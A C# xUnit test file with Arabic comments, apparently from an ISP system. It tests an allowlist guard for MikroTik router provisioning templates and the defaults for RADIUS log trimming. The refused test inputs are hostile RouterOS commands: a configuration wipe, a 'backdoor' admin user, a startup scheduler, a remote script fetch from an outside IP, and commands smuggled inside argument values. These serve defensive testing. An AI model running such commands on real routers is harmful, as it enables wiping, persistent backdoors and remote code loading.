using System;
using System.IO;
using System.Linq;
using ISPSystem.Services;
using Xunit;

namespace ISPSystem.Tests;

/// <summary>
/// حارسُ القوالبِ قائمةُ سماحٍ لا ثلاثُ كلماتٍ ممنوعة: القالبُ يُطبَّقُ على جهازٍ
/// حيٍّ يحملُ جلسةَ مشتركين، فسطرٌ واحدٌ زائدٌ — script run أو netwatch command
/// أو file — ينفّذُ على كلِّ الأجهزةِ دفعةً واحدة. والمُختبَرُ هُنا الدالةُ نفسُها
/// التي يمرُّ عليها الحفظُ والتطبيقُ، لا نصُّ المصدر.
/// </summary>
public sealed class ProvisionTemplateGuardTests
{
    [Theory]
    [InlineData("/ip hotspot add name=hs1 interface=ether1")]
    [InlineData("/ppp profile set name=5M rate-limit=512k/2M only-one=yes")]
    [InlineData("/ip address add address=10.200.0.1/24 interface=ether1")]
    [InlineData("/queue tree add name=down parent=global-in packet-mark=m1")]
    [InlineData("/system identity set name=BRJ-NWA")]
    [InlineData("/ip firewall filter add chain=forward action=drop src-address=10.0.0.0/8")]
    [InlineData("/tool ping address=1.1.1.1 count=3")]
    [InlineData("/snmp set contact=noc@shamstc.tech")]
    public void OrdinaryProvisioningCommands_PassTheGuard(string command)
        => Assert.Single(MikroTikProvisionService.Compile(command));

    [Theory]
    [InlineData("/system reset-configuration")]
    [InlineData("/system shutdown")]
    [InlineData("/system routerboard reboot")]
    [InlineData("/system package update")]
    public void WipeAndPowerLoss_NeverPass(string command)
    {
        var ex = Assert.ThrowsAny<Exception>(() => MikroTikProvisionService.Compile(command));
        Assert.Contains("ممنوع", ex.Message, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("/file print")]
    [InlineData("/user add name=backdoor password=x group=full")]
    [InlineData("/ip service set api port=8728")]
    [InlineData("/system script run name=evil")]
    [InlineData("/system scheduler add name=t start-time=startup interval=1h")]
    [InlineData("/tool netwatch add host=1.1.1.1 interval=10s")]
    [InlineData("/tool fetch url=http://185.0.0.7/x.rsc mode=http dst-address=x")]
    [InlineData("/tool torch number=10")]
    [InlineData("/ip smb share add name=pub disabled=no")]
    [InlineData("/ip geo-ip set servers=8.8.8.8")]
    public void AnythingOutsideTheAllowlist_IsRefusedAtSaveTime(string command)
    {
        var ex = Assert.ThrowsAny<Exception>(() => MikroTikProvisionService.Compile(command));
        Assert.Contains("خارجَ قائمة المسارات المسموحة", ex.Message, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("/caps-man configuration add name=c1 source=\"/system reset-configuration\"")]
    [InlineData("/ip ipsec peer add address=1.2.3.4 command=\"/tool fetch url=http://x\"")]
    [InlineData("/ip arp add address=10.0.0.9 interface=ether1 script=\"log info hi\"")]
    public void DestructivePayloadHiddenInArgs_IsRefused(string command)
        => Assert.ThrowsAny<Exception>(() => MikroTikProvisionService.Compile(command));

    [Fact]
    public void DangerousWordInsideAValue_IsNotADoor()
    {
        // المفتاحُ هو المحظورُ لا قيمتُهُ: «policy=full» داخل تعليقٍ لا يفتحُ باباً.
        var sentences = MikroTikProvisionService.Compile(
            "/ip hotspot user add name=s15 profile=default comment=\"policy=full source=old\"");
        Assert.Single(sentences);
    }

    [Fact]
    public void AllowedList_HasNoContradictionWithForbiddenChildren()
    {
        // كلُّ محظورٍ داخلَ مسموحٍ لا معنى لهُ إن كانَ أبوهُ غيرَ مسموح: القائمةُ
        // تُراجِعُ نفسَها هنا، فمسارٌ مُهمَلٌ في نصٍّ لا في السماحِ يخدعُ القارئَ.
        var forbidden = ReadArray("ForbiddenUnderAllowed");
        var allowed = ReadArray("AllowedPaths");

        foreach (var f in forbidden)
            Assert.True(allowed.Any(a => f == a || f.StartsWith(a + " ", StringComparison.Ordinal)),
                $"«{f}» محظورٌ تحتَ مسموحٍ وليسَ في القائمةِ أبٌ يمرُّ منهُ");
    }

    private static string[] ReadArray(string field)
    {
        var path = Path.Combine(RepositoryRoot(), "Services", "MikroTikProvisionService.cs");
        var source = File.ReadAllText(path);
        var start = source.IndexOf($"string[] {field} =", StringComparison.Ordinal);
        Assert.True(start >= 0, $"الحقلُ {field} مفقودٌ من الحارسِ — اختُبرَ العقدُ على ملفٍ لم يعد فيهِ.");
        var open = source.IndexOf('{', start);
        var close = source.IndexOf('}', open);
        return System.Text.RegularExpressions.Regex
            .Matches(source.Substring(open, close - open + 1), "\"([^\"]+)\"")
            .Select(m => m.Groups[1].Value)
            .ToArray();
    }

    private static string RepositoryRoot()
    {
        var directory = new DirectoryInfo(AppContext.BaseDirectory);
        while (directory is not null && !File.Exists(Path.Combine(directory.FullName, "Program.cs")))
            directory = directory.Parent;
        Assert.True(directory is not null, "جذرُ المستودعِ غيرُ موجودٍ بجانبِ الاختبار.");
        return directory.FullName;
    }
}

/// <summary>
/// صيانةُ RADIUSِ لا تمسُّ شيئاً لم يُطلَبْ: radpostauth كان ينموُ بلا نهايةٍ
/// (85,735 سطراً في ثلاثةِ أسابيعَ على الإنتاجِ) والحذفُ فيه مُعطَّلٌ افتراضياً،
/// فإذا فُعِّلَ فبحدٍّ أقصى من اللقطاتِ لا بمعمرٍ يلتهمُ الوصلةَ ليلاً.
/// </summary>
public sealed class RadacctMaintenanceContractTests
{
    [Fact]
    public void PostauthTrim_RunsOnlyWhenAskedAndOutsidePartitioning()
    {
        var source = ServiceSource();
        Assert.Contains("if (options.PostauthKeepDays > 0)", source, StringComparison.Ordinal);
        Assert.Contains("await TrimPostauthAsync(conn, options.PostauthKeepDays, report, ct);",
            source, StringComparison.Ordinal);

        // التقليمُ لا ينتظرُ التقسيم: التحويلُ إلى الأقسامِ خيارٌ تشغيليٌّ منفصل.
        var trimAt = source.IndexOf("options.PostauthKeepDays > 0", StringComparison.Ordinal);
        var partBlock = source.IndexOf("if (options.PartitioningEnabled)", StringComparison.Ordinal);
        Assert.True(trimAt > partBlock, "التقليمُ داخلَ كتلةِ التقسيمِ — يعطّلُهُ مفتاحٌ لا يخصُّهُ.");
    }

    [Fact]
    public void PostauthTrim_DefaultsToNothingDeleted()
    {
        Assert.Equal(0, new RadacctMaintenanceOptions().PostauthKeepDays);
        Assert.Equal(0, new RadacctMaintenanceOptions().KeepMonths);
    }

    [Fact]
    public void PostauthTrim_DeletesInBatchesUnderAFixedCeiling()
    {
        var source = ServiceSource();
        Assert.Contains("const int batchSize = 5000;", source, StringComparison.Ordinal);
        Assert.Contains("const int maxBatches = 400;", source, StringComparison.Ordinal);
        Assert.Contains("`authdate` < @cutoff", source, StringComparison.Ordinal);
        Assert.Contains("radpostauth_authdate_idx", source, StringComparison.Ordinal);
    }

    [Fact]
    public void ProductionSettings_KeepHalfAYearOfLoginAttempts()
    {
        var json = File.ReadAllText(Path.Combine(RepositoryRoot(), "appsettings.json"));
        var radacct = json.Substring(json.IndexOf("\"Radacct\"", StringComparison.Ordinal));
        var block = radacct.Substring(0, radacct.IndexOf('}'));
        Assert.Contains("\"PostauthKeepDays\": 180", block, StringComparison.Ordinal);
    }

    private static string ServiceSource()
    {
        var path = Path.Combine(RepositoryRoot(), "Services", "RadacctMaintenanceService.cs");
        Assert.True(File.Exists(path), "ملفُّ الصيانةِ مفقودٌ.");
        return File.ReadAllText(path);
    }

    private static string RepositoryRoot()
    {
        var directory = new DirectoryInfo(AppContext.BaseDirectory);
        while (directory is not null && !File.Exists(Path.Combine(directory.FullName, "Program.cs")))
            directory = directory.Parent;
        Assert.True(directory is not null, "جذرُ المستودعِ غيرُ موجودٍ بجانبِ الاختبار.");
        return directory.FullName;
    }
}
